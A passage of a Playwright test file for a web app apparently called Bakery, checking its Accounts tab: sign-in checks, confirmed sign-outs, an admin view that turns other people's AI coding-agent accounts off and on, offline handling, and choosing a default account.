    await expect(line.getByText("Signed in", { exact: true })).toBeVisible();
    expect(w.bindingActions).toEqual([{
      bindingId: BINDING_ID,
      action: "checks",
    }]);
  });

  test("a check that fails says so on the row and can be tried again", async ({ page }) => {
    const w = signedInWorld({ failBindingActions: 1 });
    await open(page, w, accountsPath);
    await moreButton(page, "claude").click();
    await page.getByRole("button", { name: "Check sign-in" }).click();
    const line = accountRow(page, "claude");
    await expect(line).toContainText(
      "Bakery could not check this. Try again in a moment.",
    );
    await still(page, "machine-accounts-check-failed");
    await moreButton(page, "claude").click();
    await page.getByRole("button", { name: "Check sign-in" }).click();
    await expect(line).not.toContainText("Bakery could not check this.");
    expect(w.bindingActions.length).toBe(2);
  });

  test("Sign out asks first, names the account and the machine, and Cancel changes nothing", async ({ page }) => {
    const w = signedInWorld();
    await open(page, w, accountsPath);
    await moreButton(page, "claude").click();
    await page.getByRole("button", { name: "Sign out" }).click();
    const ask = page.getByRole("alertdialog");
    await expect(ask).toContainText(
      "Sign out of sam@example.com on fixture-host?",
    );
    await expect(ask).toContainText(
      "Bakery signs this Claude Code account out on fixture-host and deletes its folder there.",
    );
    await expect(ask).toContainText(
      "Other machines, and any Claude Code sign-in on fixture-host outside Bakery, stay as they are.",
    );
    await still(page, "machine-accounts-sign-out-ask", ask);
    await ask.getByRole("button", { name: "Cancel" }).click();
    await expect(ask).toHaveCount(0);
    expect(w.bindingActions).toEqual([]);
  });

  test("Sign out asks the machine once, then the row reads Signed out with Sign in again", async ({ page }) => {
    const w = signedInWorld();
    await open(page, w, accountsPath);
    await moreButton(page, "claude").click();
    await page.getByRole("button", { name: "Sign out" }).click();
    await page.getByRole("alertdialog").getByRole("button", {
      name: "Sign out",
    }).click();
    await expect(page.getByRole("alertdialog")).toHaveCount(0);
    const line = accountRow(page, "claude");
    await expect(line.getByText("Signed out", { exact: true })).toBeVisible();
    await expect(line.getByRole("button", { name: "Sign in again" }))
      .toBeVisible();
    expect(w.bindingActions).toEqual([{
      bindingId: BINDING_ID,
      action: "sign-outs",
    }]);
  });

  test("a sign-out that fails keeps the dialog open and says so", async ({ page }) => {
    const w = signedInWorld({ failBindingActions: 1 });
    await open(page, w, accountsPath);
    await moreButton(page, "claude").click();
    await page.getByRole("button", { name: "Sign out" }).click();
    const ask = page.getByRole("alertdialog");
    await ask.getByRole("button", { name: "Sign out" }).click();
    await expect(ask).toContainText(
      "Bakery could not sign this out. Try again in a moment.",
    );
    await ask.getByRole("button", { name: "Sign out" }).click();
    await expect(ask).toHaveCount(0);
    expect(w.bindingActions.length).toBe(2);
  });
});

type SignInRow = {
  id: string;
  workerHostId: string;
  machineName: string;
  personId: string;
  personName: string;
  mine: boolean;
  modelProviderAccountId: string | null;
  agentKey: string;
  provider: string;
  plan: string | null;
  status: "signed_in" | "signed_out" | "off" | "checking";
  lastCheckedAt: string | null;
  changeKind: "turned_off" | "signed_out" | null;
  changedById: string | null;
  changedByName: string | null;
  changedAt: string | null;
};

const GRACE_BINDING_ID = "00000000-0000-4000-8000-0000000000b2";
const signInRow = (over: Partial<SignInRow> = {}): SignInRow => ({
  id: BINDING_ID,
  workerHostId: MACHINE_ID,
  machineName: "fixture-host",
  personId: MOCK_PRINCIPAL_ID,
  personName: "Sam Admin",
  mine: true,
  modelProviderAccountId: mine().id,
  agentKey: "claude_code",
  provider: "anthropic",
  plan: "max",
  status: "signed_in",
  lastCheckedAt: "2026-11-30T09:00:00.000Z",
  changeKind: null,
  changedById: null,
  changedByName: null,
  changedAt: null,
  ...over,
});
const graceRow = (over: Partial<SignInRow> = {}) =>
  signInRow({
    id: GRACE_BINDING_ID,
    personId: "00000000-0000-4000-8000-0000000000f9",
    personName: "Grace Hopper",
    mine: false,
    modelProviderAccountId: null,
    agentKey: "codex",
    provider: "openai",
    plan: "plus",
    ...over,
  });

async function everyoneRoutes(
  page: Page,
  rows: SignInRow[],
  options: { listStatus?: number } = {},
) {
  const state = { rows, reads: 0, writes: [] as string[] };
  await page.route("**/v1/workers/*/sign-ins**", (route) => {
    state.reads += 1;
    if ((options.listStatus ?? 200) !== 200) {
      return route.fulfill({
        status: options.listStatus,
        contentType: "application/problem+json",
        body: JSON.stringify({
          type: "https://bakery.example/problems/internal",
          title: "Internal error",
          status: options.listStatus,
          code: "INTERNAL_ERROR",
          retryable: false,
          detail: "Try again.",
          requestId: "00000000-0000-4000-8000-00000000f004",
          traceId: "00000000000000000000000000000004",
        }),
      });
    }
    return route.fulfill({
      status: 200,
      contentType: "application/json",
      body: JSON.stringify({ items: state.rows, nextCursor: null }),
    });
  });
  await page.route(
    /\/v1\/workers\/[^/]+\/provider-bindings\/([^/]+)\/(turn-offs|turn-ons)$/,
    (route) => {
      const path = new URL(route.request().url()).pathname;
      state.writes.push(path.split("/").pop()!);
      const target = state.rows.find((row) => path.includes(row.id))!;
      const off = path.endsWith("turn-offs");
      Object.assign(target, {
        status: off ? "off" : "signed_in",
        changeKind: off ? "turned_off" : null,
        changedById: off ? MOCK_PRINCIPAL_ID : null,
        changedByName: off ? "Sam Admin" : null,
        changedAt: off ? "2026-12-01T06:00:00.000Z" : null,
      });
      return route.fulfill({
        status: 200,
        contentType: "application/json",
        body: JSON.stringify({
          id: target.id,
          workerHostId: MACHINE_ID,
          componentKey: "harness.codex",
          provider: target.provider,
          billingRoute: "subscription",
          paymentMethodSupported: true,
          enabled: !off,
          authMode: "host_native",
          credentialLocation: "harness_host",
          modelProviderAccountId: null,
          authGeneration: 1,
          lastCheckedAt: null,
          safeProblem: null,
        }),
      });
    },
  );
  return state;
}

const everyoneView = (page: Page) =>
  page.getByRole("group", { name: "Whose accounts" }).getByText("Everyone", {
    exact: true,
  });

test.describe("the Accounts tab, Everyone view", () => {
  test("a developer sees no Mine or Everyone switch and never reads everyone's sign-ins", async ({ page }) => {
    const w = signedInWorld({ role: "developer", canManageOwn: true });
    await open(page, w, accountsPath);
    const state = await everyoneRoutes(page, [signInRow()]);
    await page.reload();
    await expect(accountRow(page, "claude")).toBeVisible();
    await expect(page.getByRole("group", { name: "Whose accounts" }))
      .toHaveCount(0);
    expect(state.reads).toBe(0);
  });

  test("the first open of Everyone reads the first page once", async ({ page }) => {
    await open(page, signedInWorld(), accountsPath);
    await expect(accountRow(page, "claude")).toBeVisible();
    await page.waitForLoadState("networkidle");
    const state = await everyoneRoutes(page, [signInRow(), graceRow()]);
    await everyoneView(page).click();
    await expect(page.locator("[data-sign-in]")).toHaveCount(2);
    await page.waitForTimeout(1500);
    expect(state.reads).toBe(1);
  });

  test(
    "on a phone every row's More sits at the same left edge",
    async ({ page }, info) => {
      test.skip(info.project.name !== "mobile", "phone layout only");
      await open(page, signedInWorld(), accountsPath);
      await everyoneRoutes(page, [signInRow(), graceRow()]);
      await expect(accountRow(page, "claude")).toBeVisible();
      await everyoneView(page).click();
      const rows = page.locator("[data-sign-in]");
      await expect(rows).toHaveCount(2);
      const lefts = [];
      for (const index of [0, 1]) {
        const more = rows.nth(index).getByRole("button", {
          name: /^More for /,
        });
        const box = (await more.boundingBox())!;
        lefts.push(Math.round(box.x));
      }
      expect(lefts[0]).toBe(lefts[1]);
    },
  );

  test("still: Everyone lists each person's sign-in with the plan only, and my own row keeps my menu", async ({ page }) => {
    await open(page, signedInWorld(), accountsPath);
    await everyoneRoutes(page, [
      signInRow(),
      graceRow(),
      graceRow({
        id: "00000000-0000-4000-8000-0000000000b3",
        agentKey: "pi",
        provider: "other",
        plan: null,
        status: "off",
        changeKind: "turned_off",
        changedById: MOCK_PRINCIPAL_ID,
        changedByName: "Sam Admin",
        changedAt: "2026-11-29T15:00:00.000Z",
      }),
    ]);
    await everyoneView(page).click();
    const rows = page.locator("[data-sign-in]");
    await expect(rows).toHaveCount(3);
    await expect(rows.nth(0)).toContainText("You");
    await expect(rows.nth(0)).toContainText("Claude Max");
    await expect(rows.nth(0).getByRole("button", { name: /^More for / }))
      .toBeVisible();
    await expect(rows.nth(1)).toContainText("Grace Hopper");
    await expect(rows.nth(1)).toContainText("ChatGPT Plus");
    await expect(rows.nth(1)).not.toContainText("@");
    await expect(rows.nth(2)).toContainText("Off");
    await expect(rows.nth(2)).toContainText("You turned this off");
    await still(page, "machine-accounts-everyone");
  });

  test("Turn off asks first, then turns another person's account off, and Turn on brings it back", async ({ page }) => {
    await open(page, signedInWorld(), accountsPath);
    const state = await everyoneRoutes(page, [signInRow(), graceRow()]);
    await everyoneView(page).click();
    await page.getByRole("button", {
      name: /More for Grace Hopper's Codex account/,
    }).click();
    await page.getByRole("navigation", { name: /^More for / }).getByRole(
      "button",
      { name: "Turn off" },
    ).click();
    const ask = page.getByRole("alertdialog");
    await expect(ask).toContainText(
      "Turn off Grace Hopper's Codex account here?",
    );
    expect(state.writes).toEqual([]);
    await ask.getByRole("button", { name: "Turn off" }).click();
    await expect(ask).toHaveCount(0);
    await expect(page.locator("[data-sign-in]").nth(1)).toContainText("Off");
    await page.getByRole("button", {
      name: /More for Grace Hopper's Codex account/,
    }).click();
    await page.getByRole("navigation", { name: /^More for / }).getByRole(
      "button",
      { name: "Turn on" },
    ).click();
    await expect(page.locator("[data-sign-in]").nth(1)).toContainText(
      "Signed in",
    );
    expect(state.writes).toEqual(["turn-offs", "turn-ons"]);
  });

  test("Sign out confirms in the danger style and Turn off keeps the plain one", async ({ page }) => {
    await open(page, signedInWorld(), accountsPath);
    await everyoneRoutes(page, [signInRow(), graceRow()]);
    await everyoneView(page).click();
    const ask = page.getByRole("alertdialog");
    for (
      const [action, variant] of [["Sign out", "destructive"], [
        "Turn off",
        "primary",
      ]]
    ) {
      await page.getByRole("button", {
        name: /More for Grace Hopper's Codex account/,
      }).click();
      await page.getByRole("navigation", { name: /^More for / }).getByRole(
        "button",
        { name: action },
      ).click();
      await expect(ask.getByRole("button", { name: action }))
        .toHaveAttribute("data-variant", variant);
      if (action === "Sign out") {
        await still(page, "machine-accounts-everyone-sign-out", ask);
      }
      await ask.getByRole("button", { name: "Cancel" }).click();
      await expect(ask).toHaveCount(0);
    }
  });

  test("on an offline machine the dialog says the change finishes when it is back", async ({ page, context }) => {
    await open(page, signedInWorld(), accountsPath);
    await everyoneRoutes(page, [signInRow(), graceRow()]);
    await everyoneView(page).click();
    await expect(page.locator("[data-sign-in]")).toHaveCount(2);
    await context.setOffline(true);
    await expect(page.getByText("is offline.", { exact: false }).first())
      .toBeVisible({ timeout: 20_000 });
    await page.getByRole("button", {
      name: /More for Grace Hopper's Codex account/,
    }).click();
    await page.getByRole("navigation", { name: /^More for / }).getByRole(
      "button",
      { name: "Sign out" },
    ).click();
    await expect(page.getByRole("alertdialog")).toContainText(
      "fixture-host is offline, so this finishes when it is back.",
    );
  });

  test("an unreadable list says so and Try again reads again", async ({ page }) => {
    await open(page, signedInWorld(), accountsPath);
    const state = await everyoneRoutes(page, [], { listStatus: 500 });
    await everyoneView(page).click();
    await expect(page.getByText("could not load the sign-ins")).toBeVisible();
    const before = state.reads;
    await page.getByRole("button", { name: "Try again" }).click();
    await expect.poll(() => state.reads).toBeGreaterThan(before);
  });

  test("with no one signed in the view says so", async ({ page }) => {
    await open(page, signedInWorld(), accountsPath);
    await everyoneRoutes(page, []);
    await everyoneView(page).click();
    await expect(page.getByText("No one is signed in yet")).toBeVisible();
    await expect(page.getByTestId("machine-everyone")).toHaveCount(0);
  });
});

const workAccount = () =>
  mine({
    id: "00000000-0000-4000-8000-0000000000d2",
    plan: "Claude Team",
    displayIdentity: "sam@work.example",
  });

const otherRow = (page: Page, agent: string) =>
  page.getByTestId(new RegExp(`^account-${agent}-other-`));

test.describe("the Accounts tab, Use by default", () => {
  test("with two accounts of mine the default says so and the other offers Use by default", async ({ page }) => {
    const w = signedInWorld({ accounts: [mine(), workAccount()] });
    await open(page, w, accountsPath);
    await expect(accountRow(page, "claude")).toContainText("Your default");
    await expect(accountRow(page, "claude")).toContainText("sam@example.com");
    const other = otherRow(page, "claude");
    await expect(other).toContainText("sam@work.example");
    await expect(other).toContainText("Not signed in here");
    await expect(other).not.toContainText("Checked");
    await expect(other).not.toContainText("Your default");
    await still(page, "machine-accounts-two-accounts");
    await other.getByRole("button", { name: /^More for / }).click();
    const menu = page.getByRole("navigation", {
      name: "More for sam@work.example",
    });
    await expect(menu.getByRole("button", { name: "Use by default" }))
      .toBeEnabled();
    await expect(menu.getByRole("button", { name: "Sign out" })).toHaveCount(0);
  });

  test("pressing Use by default sends the choice, says so, and moves the default", async ({ page }) => {
    const w = signedInWorld({ accounts: [mine(), workAccount()] });
    await open(page, w, accountsPath);
    const other = otherRow(page, "claude");
    await other.getByRole("button", { name: /^More for / }).click();
    await page.getByRole("button", { name: "Use by default" }).click();
    await expect(
      page.getByText(
        "Your Claude Code work here will use sam@work.example once you sign in with it on fixture-host.",
      ),
    ).toBeVisible();
    await expect(page.getByText("now uses")).toHaveCount(0);
    expect(w.chosenAccounts).toEqual([workAccount().id]);
    expect(w.bindingActions).toEqual([{
      bindingId: BINDING_ID,
      action: "account-choices",
    }]);
    await expect(accountRow(page, "claude")).toContainText("sam@work.example");
    await expect(accountRow(page, "claude")).toContainText("Your default");
    await expect(accountRow(page, "claude")).toContainText("Not signed in");
    await expect(accountRow(page, "claude")).not.toContainText("Nov 30");
    await expect(
      accountRow(page, "claude").getByRole("button", {
        name: "Sign in",
        exact: true,
      }),
    ).toBeVisible();
    const demoted = otherRow(page, "claude");
    await expect(demoted).toContainText("sam@example.com");
    await expect(demoted).toContainText("Not signed in here");
    await still(page, "machine-accounts-default-chosen");
  });

  test("a choice the server refuses says nothing changed and keeps the default", async ({ page }) => {
    const w = signedInWorld({
      accounts: [mine(), workAccount()],
      failBindingActions: 1,
    });
    await open(page, w, accountsPath);
    const other = otherRow(page, "claude");
    await other.getByRole("button", { name: /^More for / }).click();
    await page.getByRole("button", { name: "Use by default" }).click();
    await expect(page.getByText("Not changed.", { exact: false }))
      .toBeVisible();
    await expect(accountRow(page, "claude")).toContainText("sam@example.com");
    await expect(page.getByText("now uses")).toHaveCount(0);
  });

  test("with three accounts each alternative has its own Use by default", async ({ page }) => {
    const third = {
      ...workAccount(),
      id: "00000000-0000-4000-8000-0000000000d4",
      displayIdentity: "sam@lab.example",
    };
    const w = signedInWorld({ accounts: [mine(), workAccount(), third] });
    await open(page, w, accountsPath);
    await expect(otherRow(page, "claude")).toHaveCount(2);
    await otherRow(page, "claude").filter({ hasText: "sam@lab.example" })
      .getByRole("button", { name: /^More for / }).click();
    await page.getByRole("button", { name: "Use by default" }).click();
    expect(w.chosenAccounts).toEqual([third.id]);
    await expect(
      page.getByText(
        "Your Claude Code work here will use sam@lab.example once you sign in with it on fixture-host.",
      ),
    ).toBeVisible();
  });

  test("one account of mine shows no default wording and no Use by default", async ({ page }) => {
    await open(page, signedInWorld(), accountsPath);
    await expect(accountRow(page, "claude")).not.toContainText("Your default");
    await expect(otherRow(page, "claude")).toHaveCount(0);
    await moreButton(page, "claude").click();
    await expect(page.getByRole("button", { name: "Use by default" }))
      .toHaveCount(0);
  });

  test("another person's account on the same agent never appears as a choice", async ({ page }) => {
    const w = signedInWorld({
      accounts: [
        mine(),
        workAccount(),
        {
          ...workAccount(),
          id: "00000000-0000-4000-8000-0000000000d3",
          ownerPrincipalId: "00000000-0000-4000-8000-0000000000e9",
          displayIdentity: "ana@example.com",
        },
      ],
    });
    await open(page, w, accountsPath);
    await expect(page.getByTestId("machine-accounts")).not.toContainText(
      "ana@example.com",
    );
  });
});
